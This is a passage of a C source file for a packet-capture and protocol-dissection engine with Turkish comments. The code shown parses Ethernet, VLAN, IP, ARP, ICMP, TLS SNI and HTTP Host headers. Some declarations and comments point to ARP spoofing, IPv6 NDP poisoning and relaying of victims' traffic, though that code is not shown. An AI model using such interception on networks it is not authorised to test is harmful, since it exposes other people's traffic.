/*
 * full_monitor.c — Wireshark-style full packet capture engine
 * Her paketi layer layer dissect eder, her portu gösterir.
 * UDP'ye takılmaz, her protokolü görür.
 */

#include "siphon.h"
#include "demo.h"
#include "arp_scanner.h"
#include "passive_discovery.h"
#include "warden.h"
#include "arbiter.h"
#include "atlas.h"
#include "quic_sni.h"
#include "flight_rec.h"
#include "notifier.h"
#include "own_frames.h"
#include "capture_lanes.h"
#include "hands_off.h"
#include <pthread.h>
#include <stdatomic.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <time.h>
#include <stdarg.h>
#include <signal.h>
#include <stdint.h>

#include <pcap.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>
#include <netinet/if_ether.h>
#include <arpa/inet.h>
#include <net/if_arp.h>
#include <netpacket/packet.h>
#include <net/ethernet.h>
#include <fcntl.h>
#include <ifaddrs.h>
#include <net/if.h>
#include <poll.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <errno.h>
#include <unistd.h>

#ifndef DLT_LINUX_SLL2
#define DLT_LINUX_SLL2 276
#endif
#ifndef DLT_RAW
#define DLT_RAW 12
#endif
#ifndef DLT_IPV4
#define DLT_IPV4 228
#endif
#ifndef DLT_IPV6
#define DLT_IPV6 229
#endif


static int initialized = 0;
static atomic_int running = 0;
static platform_mutex_t global_lock;

/* Yakalama modu (GUI Tehdit Haritası göstergesi): 0=kapalı, 1=procfs, 2=pcap */
static atomic_int g_capture_mode = 0;

/* ---- Canli NIC gecisi ---- */
static char g_desired_iface[MAX_IFACE_LEN] = {0};
static atomic_int g_monitor_thread_alive = 0;
static platform_thread_t g_monitor_thread;
static int g_monitor_thread_joinable = 0;
static pthread_mutex_t g_mon_thr_lock = PTHREAD_MUTEX_INITIALIZER;

/* ---- DYNAMIC CIRCULAR PACKET BUFFER (heap-allocated; eliminates 750 MB static .bss) ---- */
#define PACKET_BUFFER_DEFAULT_CAP 4096
#define PACKET_BUFFER_MIN_CAP     256
#define PACKET_BUFFER_MAX_CAP     32768
static PacketRecord *packet_buffer = NULL;
static int g_pkt_buf_cap = PACKET_BUFFER_DEFAULT_CAP;
static int write_idx = 0;       /* next write slot (mod g_pkt_buf_cap) */
static int packet_count = 0;    /* packets currently in ring (max g_pkt_buf_cap) */
static long long total_captured = 0;  /* cumulative packets captured (stats) */
static char g_bpf_expr[256] = "";
static int  g_bpf_dirty = 0;
/* Userspace view/record BPF program: keeps kernel pcap_t 100% unfiltered so
 * WARDEN, Flight Recorder, ATLAS, and ARBITER are NEVER blinded by SIPHON filters. */
static struct bpf_program g_view_bpf;
static int  g_view_bpf_active = 0;
static int  g_view_bpf_dlt = -1;

static int pkt_buf_ensure_locked(void) {
    if (packet_buffer) return 0;
    if (g_pkt_buf_cap < PACKET_BUFFER_MIN_CAP) g_pkt_buf_cap = PACKET_BUFFER_DEFAULT_CAP;
    packet_buffer = (PacketRecord *)calloc((size_t)g_pkt_buf_cap, sizeof(PacketRecord));
    return packet_buffer ? 0 : -1;
}

/* ---- STATS ---- */
static FullStats stats;

static _Atomic long long g_last_foreign_ts = 0;   /* last packet of another device */

static pcap_t *pcap_handle = NULL;
/* Held while another thread uses pcap_handle, so that it is not closed meanwhile. */
static pthread_mutex_t g_handle_lock = PTHREAD_MUTEX_INITIALIZER;

static void monitor_break_loop(void) {
    pthread_mutex_lock(&g_handle_lock);
    if (pcap_handle) pcap_breakloop(pcap_handle);
    pthread_mutex_unlock(&g_handle_lock);
}
static atomic_int g_datalink_type = 1; /* DLT_EN10MB default */
static _Thread_local int g_siphon_sandbox_dissect = 0;
/* A recording that somebody looks at is no traffic. */
#define SEEN(kind) do { if (!g_siphon_sandbox_dissect) __sync_fetch_and_add(&stats.kind, 1); } while (0)

/* ---- Ileri bildirimler (sonra tanimlananlar) ---- */
static void arp_spoof_note_seen(PacketRecord *pkt);
static void pcap_dump_record(const struct pcap_pkthdr *header, const u_char *packet);
static int  spoof_get_own_mac(const char *iface, unsigned char *mac);
static int  spoof_get_own_ip(const char *iface, char *ip_out, int ip_len);
static int  spoof_parse_mac(const char *s, unsigned char mac[6]);
static void ndp_poison_cycle(int raw_fd, const char *iface);
static int  ndp_resolve_gateway_v6(char *gw6, int gw6_len);

/* ---- Acilan yakalama arayuzu ---- */
static char g_capture_opened_iface[MAX_IFACE_LEN] = {0};

/* ---- SPAN / Port Mirror tespiti ---- */
static unsigned long g_foreign_frame_count = 0;
static int  g_mirror_suspected = 0;
static pthread_mutex_t g_health_lock = PTHREAD_MUTEX_INITIALIZER;
static CaptureHealth   g_health;
static unsigned char g_own_mac_mirror[6];
static int  g_own_mac_mirror_valid = 0;
/* Kendi IP'miz: IDS'e yalnizca gercekten bizden CIKAN (TX) kareleri
 * beslemek icin kullanilir. MITM relay kopyalarinda src MAC bizim ama
 * src IP kurban oldugu icin bu ayrim relay kopyalarini disarida tutar. */
static char g_own_ip_monitor[16] = {0};
static int  g_own_ip_monitor_valid = 0;
#define OWN_IPS_MAX 32
typedef struct {
    int     family;
    uint8_t addr[16];
} OwnLocalIp;
static OwnLocalIp g_own_ips[OWN_IPS_MAX];
static int        g_own_ip_count = 0;
static pthread_mutex_t g_own_ips_lock = PTHREAD_MUTEX_INITIALIZER;

/* ---- PCAP disk kaydi ---- */
static pcap_dumper_t *g_pcap_dumper = NULL;
static char g_pcap_dump_path[512] = {0};
static unsigned long long g_pcap_dump_bytes = 0;
static unsigned long long g_pcap_dump_packets = 0;
static platform_mutex_t g_dump_lock = PTHREAD_MUTEX_INITIALIZER;
static int  g_dump_lock_init = 1;

/* ---- Cihaz aktivite halka tamponu ---- */
#define ACT_RING_SIZE 64
typedef struct {
    double timestamp;
    char mac[MAX_MAC_LEN];
    char sip[MAX_IP_LEN];
    char dip[MAX_IP_LEN];
    char proto[16];
} ActEntry;
static ActEntry g_act_ring[ACT_RING_SIZE];
static int g_act_head = 0;
static int g_act_count = 0;

/* ==================================================================
 *   DISSECTOR LAYER — her protokol için ayrı fonksiyon
 * ================================================================== */
static void dissect_ipv4(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_ipv6(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_arp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_icmp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_icmpv6(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_tcp(PacketRecord *pkt, const u_char *data, int len, int base_off, int ip_payload_len);
static void dissect_udp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_quic(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_dns(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_dns_tcp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_http(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_tls(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_dhcp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_mdns(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_llmnr(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_netbios(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_ssdp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_ntp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_snmp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_syslog(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_tftp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_mysql(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_postgres(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_redis(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_mongodb(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_ssh(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_ftp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_smtp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_pop3(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_imap(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_rdp(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_vnc(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_stun(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_raw_text(PacketRecord *pkt, const u_char *data, int len, int base_off, int sport, int dport);
/* Sprint 3 dissector'lari */
static void dissect_smb2(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_kerberos(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_mqtt(PacketRecord *pkt, const u_char *data, int len, int base_off);
static void dissect_modbus(PacketRecord *pkt, const u_char *data, int len, int base_off);
static int parse_dns_name(char *out, int out_len, const u_char *data, int off, int max_off);

static void layer_text(char *to, const char *from, size_t sz) {
    const size_t n = strnlen(from, sz - 1);
    memcpy(to, from, n);
    to[n] = '\0';
}

static void add_layer(PacketRecord *pkt, PduLayerType type, const char *name,
                      const char *summary, int offset, int len, const char *fields_fmt, ...) {
    if (pkt->layer_count >= MAX_LAYERS) return;
    PduLayer *L = &pkt->layers[pkt->layer_count++];
    L->type = type;
    layer_text(L->name, name, sizeof(L->name));
    layer_text(L->summary, summary, sizeof(L->summary));
    L->offset = offset;
    L->length = len;

    if (fields_fmt) {
        va_list va;
        va_start(va, fields_fmt);
        vsnprintf(L->fields, sizeof(L->fields), fields_fmt, va);
        va_end(va);
    } else {
        L->fields[0] = '\0';
    }
}

/* ---------- ETHERNET / VLAN ---------- */
static int is_vlan_tpid(int t) {
    return t == 0x8100 || t == 0x88a8 || t == 0x9100;
}

/* 802.1Q / 802.1ad / QinQ etiketlerini soyar; metadata PacketRecord'a yazar. */
static void dissect_vlan_chain(PacketRecord *pkt, const u_char *data, int caplen,
                               int start_off, int *eth_type_io, int *off_io,
                               char *fields, size_t fields_len) {
    int eth_type = *eth_type_io;
    int off = start_off;
    pkt->vlan_count = 0;
    if (fields && fields_len) fields[0] = '\0';
    size_t used = 0;
    while (is_vlan_tpid(eth_type) && caplen >= off + 4 && pkt->vlan_count < 3) {
        int tci = (data[off] << 8) | data[off + 1];
        int vid = tci & 0x0FFF;
        int idx = pkt->vlan_count++;
        pkt->vlan_tpid[idx] = (unsigned short)eth_type;
        pkt->vlan_tci[idx] = (unsigned short)tci;
        pkt->vlan_id[idx] = (unsigned short)vid;
        if (fields && used + 1 < fields_len) {
            int n = snprintf(fields + used, fields_len - used,
                             "VLAN: ID %d (TPID 0x%04x, PCP %d, DEI %d)\n",
                             vid, eth_type, (tci >> 13) & 7, (tci >> 12) & 1);
            if (n > 0) used += (size_t)n;
        }
        eth_type = (data[off + 2] << 8) | data[off + 3];
        off += 4;
    }
    *eth_type_io = eth_type;
    *off_io = off;
}

static void dissect_ethernet(PacketRecord *pkt, const u_char *data, int caplen) {
    if (caplen < 14) return;

    snprintf(pkt->dst_mac, sizeof(pkt->dst_mac), "%02x:%02x:%02x:%02x:%02x:%02x",
             data[0], data[1], data[2], data[3], data[4], data[5]);
    snprintf(pkt->src_mac, sizeof(pkt->src_mac), "%02x:%02x:%02x:%02x:%02x:%02x",
             data[6], data[7], data[8], data[9], data[10], data[11]);

    int eth_type = (data[12] << 8) | data[13];
    int off = 14;
    char vlan_fields[256];
    dissect_vlan_chain(pkt, data, caplen, off, &eth_type, &off,
                       vlan_fields, sizeof(vlan_fields));

    char summary[128];
    snprintf(summary, sizeof(summary), "Src: %s → Dst: %s", pkt->src_mac, pkt->dst_mac);
    add_layer(pkt, LAYER_ETHERNET, "Ethernet II", summary, 0, off,
              "Destination: %s\nSource: %s\nType: 0x%04x\n%s",
              pkt->dst_mac, pkt->src_mac, eth_type, vlan_fields);

    /* Sonraki katmana geç */
    switch (eth_type) {
        case 0x0800: dissect_ipv4(pkt, data + off, caplen - off, off); break;
        case 0x0806: dissect_arp(pkt, data + off, caplen - off, off); break;
        case 0x86dd: dissect_ipv6(pkt, data + off, caplen - off, off); break;
        default:
            strncpy(pkt->protocol, "ETH", sizeof(pkt->protocol) - 1);
            snprintf(pkt->info, sizeof(pkt->info), "Ethernet type 0x%04x", eth_type);
            break;
    }
}

/* ---------- Linux SLL (Cooked Capture) ---------- */
/* Used by the 'any' pseudo-device. Header is 16 bytes:
 *   [0-1]  Packet type (0=unicast to us, 4=sent by us, ...)
 *   [2-3]  ARPHRD type
 *   [4-5]  Link-layer address length
 *   [6-13] Link-layer address (8 bytes, zero-padded)
 *   [14-15] EtherType
 */
static void dissect_linux_sll(PacketRecord *pkt, const u_char *data, int caplen) {
    if (caplen < 16) return;

    int pkt_type = (data[0] << 8) | data[1];
    int addr_len = (data[4] << 8) | data[5];
    int eth_type = (data[14] << 8) | data[15];

    /* Extract MAC from SLL header if available */
    if (addr_len >= 6) {
        snprintf(pkt->src_mac, sizeof(pkt->src_mac), "%02x:%02x:%02x:%02x:%02x:%02x",
                 data[6], data[7], data[8], data[9], data[10], data[11]);
    }
    /* SLL doesn't give us the destination MAC directly */
    if (pkt_type == 0) {
        strncpy(pkt->dst_mac, "(us)", sizeof(pkt->dst_mac) - 1);
    } else if (pkt_type == 4) {
        /* Outgoing: source is us, swap */
        strncpy(pkt->dst_mac, pkt->src_mac, sizeof(pkt->dst_mac) - 1);
        strncpy(pkt->src_mac, "(us)", sizeof(pkt->src_mac) - 1);
    }

    int off = 16;
    char vlan_fields[256];
    dissect_vlan_chain(pkt, data, caplen, off, &eth_type, &off,
                       vlan_fields, sizeof(vlan_fields));

    char summary[128];
    snprintf(summary, sizeof(summary), "Linux SLL type=%d ethertype=0x%04x%s",
             pkt_type, eth_type, pkt->vlan_count ? " (VLAN)" : "");
    add_layer(pkt, LAYER_ETHERNET, "Linux Cooked Capture", summary, 0, off,
              "Packet Type: %d\nAddress Length: %d\nEtherType: 0x%04x\n%s",
              pkt_type, addr_len, eth_type, vlan_fields);

    switch (eth_type) {
        case 0x0800: dissect_ipv4(pkt, data + off, caplen - off, off); break;
        case 0x0806: dissect_arp(pkt, data + off, caplen - off, off); break;
        case 0x86dd: dissect_ipv6(pkt, data + off, caplen - off, off); break;
        default:
            strncpy(pkt->protocol, "SLL", sizeof(pkt->protocol) - 1);
            snprintf(pkt->info, sizeof(pkt->info), "SLL type 0x%04x", eth_type);
            break;
    }
}

/* ---------- Linux SLL2 (DLT_LINUX_SLL2 = 276, 20 bytes) ----------
 *   [0-1]   Protocol (EtherType)
 *   [2-3]   Reserved
 *   [4-7]   Interface index
 *   [8-9]   ARPHRD type
 *   [10]    Packet type (0=to us, 4=outgoing)
 *   [11]    Link-layer address length
 *   [12-19] Link-layer address (8 bytes)
 */
static void dissect_linux_sll2(PacketRecord *pkt, const u_char *data, int caplen) {
    if (caplen < 20) return;

    int eth_type = (data[0] << 8) | data[1];
    int pkt_type = data[10];
    int addr_len = data[11];

    if (addr_len >= 6) {
        snprintf(pkt->src_mac, sizeof(pkt->src_mac), "%02x:%02x:%02x:%02x:%02x:%02x",
                 data[12], data[13], data[14], data[15], data[16], data[17]);
    }
    if (pkt_type == 0) {
        strncpy(pkt->dst_mac, "(us)", sizeof(pkt->dst_mac) - 1);
    } else if (pkt_type == 4) {
        strncpy(pkt->dst_mac, pkt->src_mac, sizeof(pkt->dst_mac) - 1);
        strncpy(pkt->src_mac, "(us)", sizeof(pkt->src_mac) - 1);
    }

    int off = 20;
    char vlan_fields[256];
    dissect_vlan_chain(pkt, data, caplen, off, &eth_type, &off,
                       vlan_fields, sizeof(vlan_fields));

    char summary[128];
    snprintf(summary, sizeof(summary), "Linux SLL2 type=%d ethertype=0x%04x%s",
             pkt_type, eth_type, pkt->vlan_count ? " (VLAN)" : "");
    add_layer(pkt, LAYER_ETHERNET, "Linux Cooked Capture v2", summary, 0, off,
              "Packet Type: %d\nAddress Length: %d\nEtherType: 0x%04x\n%s",
              pkt_type, addr_len, eth_type, vlan_fields);

    switch (eth_type) {
        case 0x0800: dissect_ipv4(pkt, data + off, caplen - off, off); break;
        case 0x0806: dissect_arp(pkt, data + off, caplen - off, off); break;
        case 0x86dd: dissect_ipv6(pkt, data + off, caplen - off, off); break;
        default:
            strncpy(pkt->protocol, "SLL2", sizeof(pkt->protocol) - 1);
            snprintf(pkt->info, sizeof(pkt->info), "SLL2 type 0x%04x", eth_type);
            break;
    }
}

/* ---------- IPv4 ---------- */
static void dissect_ipv4(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 20) return;
    int ver_ihl = data[0];
    int ihl = (ver_ihl & 0x0F) * 4;
    if (ihl < 20 || ihl > len) return;

    snprintf(pkt->src_ip, sizeof(pkt->src_ip), "%d.%d.%d.%d",
             data[12], data[13], data[14], data[15]);
    snprintf(pkt->dst_ip, sizeof(pkt->dst_ip), "%d.%d.%d.%d",
             data[16], data[17], data[18], data[19]);

    pkt->ttl = data[8];
    int proto = data[9];
    int total_len = (data[2] << 8) | data[3];

    char summary[128];
    snprintf(summary, sizeof(summary), "Src: %s → Dst: %s TTL=%d",
             pkt->src_ip, pkt->dst_ip, pkt->ttl);
    add_layer(pkt, LAYER_IPV4, "Internet Protocol Version 4", summary, base_off, ihl,
              "Version: 4\nHeader Length: %d bytes\nTotal Length: %d\n"
              "Identification: 0x%04x\nFlags: 0x%x\nTTL: %d\nProtocol: %d\n"
              "Source: %s\nDestination: %s",
              ihl, total_len,
              (data[4] << 8) | data[5], (data[6] >> 5) & 7,
              pkt->ttl, proto, pkt->src_ip, pkt->dst_ip);

    int next_off = base_off + ihl;
    int remaining = len - ihl;
    int ip_pay = (total_len >= ihl) ? (total_len - ihl) : remaining;
    if (ip_pay > remaining) ip_pay = remaining;

    int frag_off = ((data[6] & 0x1F) << 8) | data[7];
    if (frag_off != 0) {
        strncpy(pkt->protocol, "IPv4", sizeof(pkt->protocol) - 1);
        snprintf(pkt->info, sizeof(pkt->info), "%s → %s IPv4 fragment (offset %d)",
                 pkt->src_ip, pkt->dst_ip, frag_off * 8);
        return;
    }

    switch (proto) {
        case 1:  dissect_icmp(pkt, data + ihl, ip_pay, next_off); break;
        case 6:  dissect_tcp(pkt, data + ihl, ip_pay, next_off, ip_pay); break;
        case 17: dissect_udp(pkt, data + ihl, ip_pay, next_off); break;
        default:
            strncpy(pkt->protocol, "IPv4", sizeof(pkt->protocol) - 1);
            snprintf(pkt->info, sizeof(pkt->info), "Protocol %d (%s)", proto, ip_proto_name(proto));
            break;
    }
}

/* ---------- IPv6 ---------- */
static void dissect_ipv6(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 40) return;

    unsigned int vtc = ((unsigned int)data[0] << 24) | (data[1] << 16) |
                        (data[2] << 8) | data[3];
    int payload_len = (data[4] << 8) | data[5];
    int next_hdr = data[6];
    int hop_limit = data[7];

    /* Jumbogram (payload_len==0) veya truncate durumunda eldeki veriyle sinirla */
    if (payload_len <= 0 || payload_len > len - 40) payload_len = len - 40;

    struct in6_addr sa, da;
    memset(&sa, 0, sizeof(sa));
    memset(&da, 0, sizeof(da));
    memcpy(sa.s6_addr, data + 8, 16);
    memcpy(da.s6_addr, data + 24, 16);
    char src6[INET6_ADDRSTRLEN], dst6[INET6_ADDRSTRLEN];
    if (!inet_ntop(AF_INET6, &sa, src6, sizeof(src6))) strncpy(src6, "?", sizeof(src6) - 1);
    if (!inet_ntop(AF_INET6, &da, dst6, sizeof(dst6))) strncpy(dst6, "?", sizeof(dst6) - 1);
    strncpy(pkt->src_ip, src6, sizeof(pkt->src_ip) - 1);
    strncpy(pkt->dst_ip, dst6, sizeof(pkt->dst_ip) - 1);
    pkt->ttl = hop_limit;

    char sum[160];
    snprintf(sum, sizeof(sum), "Src: %s → Dst: %s HopLimit=%d", src6, dst6, hop_limit);
    add_layer(pkt, LAYER_IPV6, "Internet Protocol Version 6", sum, base_off, 40,
              "Version: %d\nTraffic Class: 0x%02x\nFlow Label: 0x%05x\nPayload Length: %d\n"
              "Next Header: %d (%s)\nHop Limit: %d\nSource: %s\nDestination: %s",
              (vtc >> 28) & 0xF, (vtc >> 20) & 0xFF, vtc & 0xFFFFF,
              payload_len, next_hdr, ip_proto_name(next_hdr), hop_limit, src6, dst6);

    int off = 40;
    int remaining = payload_len;

    /* Extension header zinciri: 0 (Hop-by-Hop), 43 (Routing), 60 (Dest Opt),
       44 (Fragment), 51 (AH). Fragmanin ilk parcasi degilse ust katman cozulemez. */
    while (remaining > 0) {
        if (next_hdr == 6 || next_hdr == 17 || next_hdr == 58) break; /* TCP/UDP/ICMPv6 */
        if (next_hdr == 44) { /* Fragment */
            if (remaining < 8) return;
            int frag_word = (data[off + 2] << 8) | data[off + 3];
            int frag_off = (frag_word >> 3) & 0x1FFF;
            next_hdr = data[off];
            off += 8;
            remaining -= 8;
            if (frag_off != 0) {
                strncpy(pkt->protocol, "IPv6", sizeof(pkt->protocol) - 1);
                snprintf(pkt->info, sizeof(pkt->info), "%s → %s IPv6 fragment (offset %d)",
                         src6, dst6, frag_off * 8);
                return;
            }
            continue;
        }
        if (next_hdr == 0 || next_hdr == 43 || next_hdr == 60) { /* HBH/Routing/DestOpt */
            if (remaining < 2) return;
            int eh_len = (data[off + 1] + 1) * 8;
            if (eh_len > remaining) return;
            next_hdr = data[off];
            off += eh_len;
            remaining -= eh_len;
            continue;
        }
        if (next_hdr == 51) { /* AH */
            if (remaining < 2) return;
            int ah_len = (data[off + 1] + 2) * 4;
            if (ah_len > remaining) return;
            next_hdr = data[off];
            off += ah_len;
            remaining -= ah_len;
            continue;
        }
        break; /* Bilinmeyen next header */
    }

    switch (next_hdr) {
        case 6:  dissect_tcp(pkt, data + off, remaining, base_off + off, remaining); break;
        case 17: dissect_udp(pkt, data + off, remaining, base_off + off); break;
        case 58: dissect_icmpv6(pkt, data + off, remaining, base_off + off); break;
        default:
            strncpy(pkt->protocol, "IPv6", sizeof(pkt->protocol) - 1);
            snprintf(pkt->info, sizeof(pkt->info), "%s → %s Next: %d (%s)",
                     src6, dst6, next_hdr, ip_proto_name(next_hdr));
            break;
    }
}

/* ---------- ARP ---------- */
static void dissect_arp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 28) return;
    int htype = (data[0] << 8) | data[1];
    int ptype = (data[2] << 8) | data[3];
    // int hlen = data[4];
    // int plen = data[5];
    int op = (data[6] << 8) | data[7];

    const char *op_str = (op == 1) ? "Request" : (op == 2) ? "Reply" : "Unknown";
    char sha[18], spa[16], tha[18], tpa[16];
    snprintf(sha, sizeof(sha), "%02x:%02x:%02x:%02x:%02x:%02x",
             data[8], data[9], data[10], data[11], data[12], data[13]);
    snprintf(spa, sizeof(spa), "%d.%d.%d.%d", data[14], data[15], data[16], data[17]);
    snprintf(tha, sizeof(tha), "%02x:%02x:%02x:%02x:%02x:%02x",
             data[18], data[19], data[20], data[21], data[22], data[23]);
    snprintf(tpa, sizeof(tpa), "%d.%d.%d.%d", data[24], data[25], data[26], data[27]);

    strncpy(pkt->protocol, "ARP", sizeof(pkt->protocol) - 1);
    if (op == 1)
        snprintf(pkt->info, sizeof(pkt->info), "Who has %s? Tell %s", tpa, spa);
    else
        snprintf(pkt->info, sizeof(pkt->info), "%s is at %s", spa, sha);

    /* Gercek trafik gorunumu: ARP kayitlarinda da IP alanlarini doldur */
    strncpy(pkt->src_ip, spa, sizeof(pkt->src_ip) - 1);
    strncpy(pkt->dst_ip, tpa, sizeof(pkt->dst_ip) - 1);

    add_layer(pkt, LAYER_ARP, "Address Resolution Protocol", pkt->info, base_off, 28,
              "Hardware type: %d\nProtocol type: 0x%04x\nOpcode: %s (%d)\n"
              "Sender MAC: %s\nSender IP: %s\nTarget MAC: %s\nTarget IP: %s",
              htype, ptype, op_str, op, sha, spa, tha, tpa);

    SEEN(arp);
}

/* ---------- ICMP ---------- */
static void dissect_icmp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 8) return;
    int type = data[0];
    int code = data[1];

    const char *type_str;
    switch (type) {
        case 0:  type_str = "Echo Reply"; break;
        case 3:  type_str = "Destination Unreachable"; break;
        case 5:  type_str = "Redirect"; break;
        case 8:  type_str = "Echo Request"; break;
        case 11: type_str = "Time Exceeded"; break;
        default: type_str = "Other"; break;
    }

    strncpy(pkt->protocol, "ICMP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s (type=%d code=%d)", type_str, type, code);
    add_layer(pkt, LAYER_ICMP, "Internet Control Message Protocol", pkt->info, base_off, len,
              "Type: %d (%s)\nCode: %d\nChecksum: 0x%04x",
              type, type_str, code, (data[2] << 8) | data[3]);

    SEEN(icmp);
}

/* ---------- ICMPv6 ---------- */
static void dissect_icmpv6(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 4) return;
    int type = data[0];
    int code = data[1];

    const char *type_str;
    switch (type) {
        case 1:   type_str = "Destination Unreachable"; break;
        case 2:   type_str = "Packet Too Big"; break;
        case 3:   type_str = "Time Exceeded"; break;
        case 4:   type_str = "Parameter Problem"; break;
        case 128: type_str = "Echo Request"; break;
        case 129: type_str = "Echo Reply"; break;
        case 133: type_str = "Router Solicitation"; break;
        case 134: type_str = "Router Advertisement"; break;
        case 135: type_str = "Neighbor Solicitation"; break;
        case 136: type_str = "Neighbor Advertisement"; break;
        default:  type_str = "Other"; break;
    }

    strncpy(pkt->protocol, "ICMPv6", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s (type=%d code=%d)", type_str, type, code);
    add_layer(pkt, LAYER_ICMP, "Internet Control Message Protocol v6", pkt->info, base_off, len,
              "Type: %d (%s)\nCode: %d\nChecksum: 0x%04x",
              type, type_str, code, (data[2] << 8) | data[3]);

    SEEN(icmp);
}

/* ==================================================================
 *   ALAN ADI (SITE) CIKARIMI YARDIMCILARI
 *   DNS / TLS-SNI / HTTP-Host / QUIC-SNI katmanlarindan normalize
 *   edilmis (kucuk harf, nokta kirpilmis) alan adi uretir.
 * ================================================================== */

/* Kucuk harfe cevir, bastaki/sondaki nokta-bosluk-CR-LF kirp */
static void domain_normalize(char *s) {
    if (!s) return;
    char *p = s;
    while (*p == '.' || *p == ' ' || *p == '\t' || *p == '\r' || *p == '\n') p++;
    if (p != s) memmove(s, p, strlen(p) + 1);
    size_t n = strlen(s);
    while (n > 0) {
        char c = s[n - 1];
        if (c == '.' || c == ' ' || c == '\t' || c == '\r' || c == '\n') s[--n] = '\0';
        else break;
    }
    for (char *q = s; *q; q++)
        if (*q >= 'A' && *q <= 'Z') *q = (char)(*q - 'A' + 'a');
}

/* TLS ClientHello icinden SNI cikar. data = TLS kayit basi (0x16 0x03 ...) */
static int tls_extract_sni(const u_char *data, int len, char *out, int out_len) {
    if (!data || !out || out_len <= 1 || len < 9) return 0;
    if (data[0] != 0x16 || data[1] != 0x03) return 0;
    int rec_len = (data[3] << 8) | data[4];
    if (5 + rec_len > len) rec_len = len - 5;
    const u_char *hs = data + 5;
    int hs_len = rec_len;
    if (hs_len < 4 || hs[0] != 0x01) return 0;
    int ch_len = (hs[1] << 16) | (hs[2] << 8) | hs[3];
    if (ch_len > hs_len - 4) ch_len = hs_len - 4;
    const u_char *b = hs + 4;
    int blen = ch_len;
    int off = 0;
    if (blen < 2 + 32 + 1) return 0;
    off += 2 + 32;
    int sid = b[off]; off += 1 + sid;
    if (off + 2 > blen) return 0;
    int cipher = (b[off] << 8) | b[off + 1]; off += 2 + cipher;
    if (off + 1 > blen) return 0;
    int comp = b[off]; off += 1 + comp;
    if (off + 2 > blen) return 0;
    int ext_total = (b[off] << 8) | b[off + 1]; off += 2;
    int ext_end = off + ext_total;
    if (ext_end > blen) ext_end = blen;
    while (off + 4 <= ext_end) {
        int etype = (b[off] << 8) | b[off + 1];
        int elen  = (b[off + 2] << 8) | b[off + 3];
        off += 4;
        if (off + elen > blen) break;
        if (etype == 0x0000 && elen > 5) {
            int ntype = b[off + 2];
            int nlen  = (b[off + 3] << 8) | b[off + 4];
            if (ntype == 0 && nlen > 0 && 5 + nlen <= elen) {
                int cp = (nlen < out_len - 1) ? nlen : out_len - 1;
                memcpy(out, b + off + 5, cp);
                out[cp] = '\0';
                domain_normalize(out);
                return out[0] ? 1 : 0;
            }
        }
        off += elen;
    }
    return 0;
}

/* HTTP istek/yanit icindeki Host basligini bul (buyuk/kucuk harf duyarsiz) */
static int find_http_host(const u_char *data, int len, char *out, int out_len) {
    if (!data || !out || out_len <= 1) return 0;
    for (int i = 0; i + 5 <= len; i++) {
        if (i != 0 && data[i - 1] != '\n') continue;
        char c0 = (char)data[i], c1 = (char)data[i + 1], c2 = (char)data[i + 2], c3 = (char)data[i + 3];
        if ((c0 | 0x20) != 'h' || (c1 | 0x20) != 'o' || (c2 | 0x20) != 's' || (c3 | 0x20) != 't') continue;
        if (data[i + 4] != ':') continue;
        int p = i + 5;
        while (p < len && (data[p] == ' ' || data[p] == '\t')) p++;
        int e = p;
        while (e < len && data[e] != '\r' && data[e] != '\n' && data[e] != ':' &&
               data[e] != ' ' && data[e] != '\t') e++;
        int hl = e - p;
        if (hl <= 0) continue;
        int cp = (hl < out_len - 1) ? hl : out_len - 1;
        memcpy(out, data + p, cp);
        out[cp] = '\0';
        domain_normalize(out);
        return out[0] ? 1 : 0;
    }
    return 0;
}

/* ---------- TCP ---------- */
static void dissect_tcp(PacketRecord *pkt, const u_char *data, int len, int base_off, int ip_payload_len) {
    if (len < 20) return;
    int sport = (data[0] << 8) | data[1];
    int dport = (data[2] << 8) | data[3];
